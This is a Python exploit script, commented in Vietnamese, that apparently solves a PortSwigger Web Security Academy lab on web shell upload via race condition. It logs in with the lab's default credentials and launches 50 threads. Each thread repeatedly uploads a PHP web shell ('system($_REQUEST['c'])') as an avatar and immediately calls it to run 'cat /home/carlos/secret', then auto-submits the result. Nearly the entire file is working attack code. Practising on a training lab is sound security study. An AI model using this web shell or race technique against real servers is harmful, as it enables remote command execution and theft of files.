# python file_upload_solution_7.py -t https://0af200ec03524788810d1be400f800b4.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import sys
import concurrent.futures
import urllib3
from requests.adapters import HTTPAdapter

# Tắt cảnh báo ép traffic qua Burp Suite (verify=False)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class FileUploadExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password
        
        self.session = requests.Session()
        
        # Mở rộng Bể kết nối - Connection Pool
        # Mặc định requests chỉ cho 10 kết nối cùng lúc. Nếu chạy 50 luồng, 40 luồng kia 
        # sẽ phải tốn thời gian xây "đường truyền mới" (TCP Handshake).
        # HTTPAdapter ở đây giúp mở rộng con đường thành 100 làn xe. Cả 50 luồng sẽ có sẵn 
        # đường để chạy ngay lập tức, triệt tiêu độ trễ, đâm sầm vào Server cùng 1 tích tắc.
        # Mở rộng giới hạn Connection Pool lên 100 kết nối để chạy 50 luồng không bị nghẽn
        adapter = HTTPAdapter(pool_connections=100, pool_maxsize=100)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        self.is_done = False
        self.flag = None

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {"http": proxy, "https": proxy}
            self.session.verify = False

    def extract_csrf(self, html_text):
        match = re.search(r'name="csrf"\s+value="([^"]+)"', html_text)
        return match.group(1) if match else None

    def login(self):
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        
        csrf_token = self.extract_csrf(res.text)
        if not csrf_token: 
            return False
        
        data = {"username": self.username, "password": self.password, "csrf": csrf_token}
        res_post = self.session.post(login_url, data=data)
        
        return "Log out" in res_post.text

		# Tạo bể luồng (Thread Pool)
    def exploit_task(self, account_url, upload_url, shell_url, payload_content):
        # Chạy liên tục cho đến khi 1 luồng nào đó lấy được cờ
        while not self.is_done:
            try:
                # 1. GET: Lấy CSRF Token cho mỗi lần upload
                res_acc = self.session.get(account_url)
                fresh_csrf = self.extract_csrf(res_acc.text)
                
                if not fresh_csrf:
                    continue # Nếu lỗi mạng không lấy được token, bỏ qua để chạy lại vòng lặp

                # 2. POST: Gửi Payload kèm Token mới nhất
                files = {"avatar": ("race.php", payload_content, "application/x-httpd-php")}
                data = {"user": self.username, "csrf": fresh_csrf}
                self.session.post(upload_url, data=data, files=files)
                
                # 3. GET: Ngay lập tức gọi truy cập Shell
                res_shell = self.session.get(shell_url)
                
                # 4. Kiểm tra kết quả
                if res_shell.status_code == 200 and len(res_shell.text.strip()) > 5 and "<?php" not in res_shell.text:
                    self.flag = res_shell.text.strip()
                    self.is_done = True # Phát tín hiệu dừng mọi luồng!
            except Exception:
                pass # Bỏ qua lỗi ngắt kết nối để các luồng không bị sập

    def execute(self):
        account_url = f"{self.url}/my-account"
        upload_url = f"{self.url}/my-account/avatar"
        
        raw_cmd = "cat /home/carlos/secret"
        shell_url = f"{self.url}/files/avatars/race.php?c={urllib.parse.quote(raw_cmd)}"
        payload = "<?php system($_REQUEST['c']); ?>"

        print("[*] Launching Race Condition.")
        
        # Tạo THREAD POOL
        # Chạy 50 luồng cùng lúc
        with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
            for _ in range(50):
                # Lệnh phát việc
                # Cú pháp: executor.submit(TÊN_HÀM_KHÔNG_CÓ_NGOẶC, tham_số_1, tham_số_2, ...)
                # Chú ý: Hàm self.exploit_task không có ngoặc tròn ().
                executor.submit(self.exploit_task, account_url, upload_url, shell_url, payload)

        if self.flag:
            print(f"[+] Race Condition SUCCESS! Flag: {self.flag}")
            
            # Tự động nộp bài
            print("[*] Submitting solution...")
            # Lấy CSRF để nộp bài
            res_submit_page = self.session.get(f"{self.url}/submitSolution")
            submit_csrf = self.extract_csrf(res_submit_page.text)
            
            submit_data = {'answer': self.flag, 'csrf': submit_csrf}
            res_submit = self.session.post(f"{self.url}/submitSolution", data=submit_data)
            
            if res_submit.status_code == 200:
                print("[*] LAB SOLVED!")

def main():
    parser = argparse.ArgumentParser(description="Lab: Web shell upload via race condition")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--user", default="wiener", help="Username (default: wiener)")
    parser.add_argument("-p", "--password", default="peter", help="Password (default: peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = FileUploadExploit(args.target, args.user, args.password, args.proxy)

    if not exploit_bot.login():
        print("[-] Aborting: Login sequence failed.")
        sys.exit(1)

    exploit_bot.execute()

if __name__ == "__main__":
    main()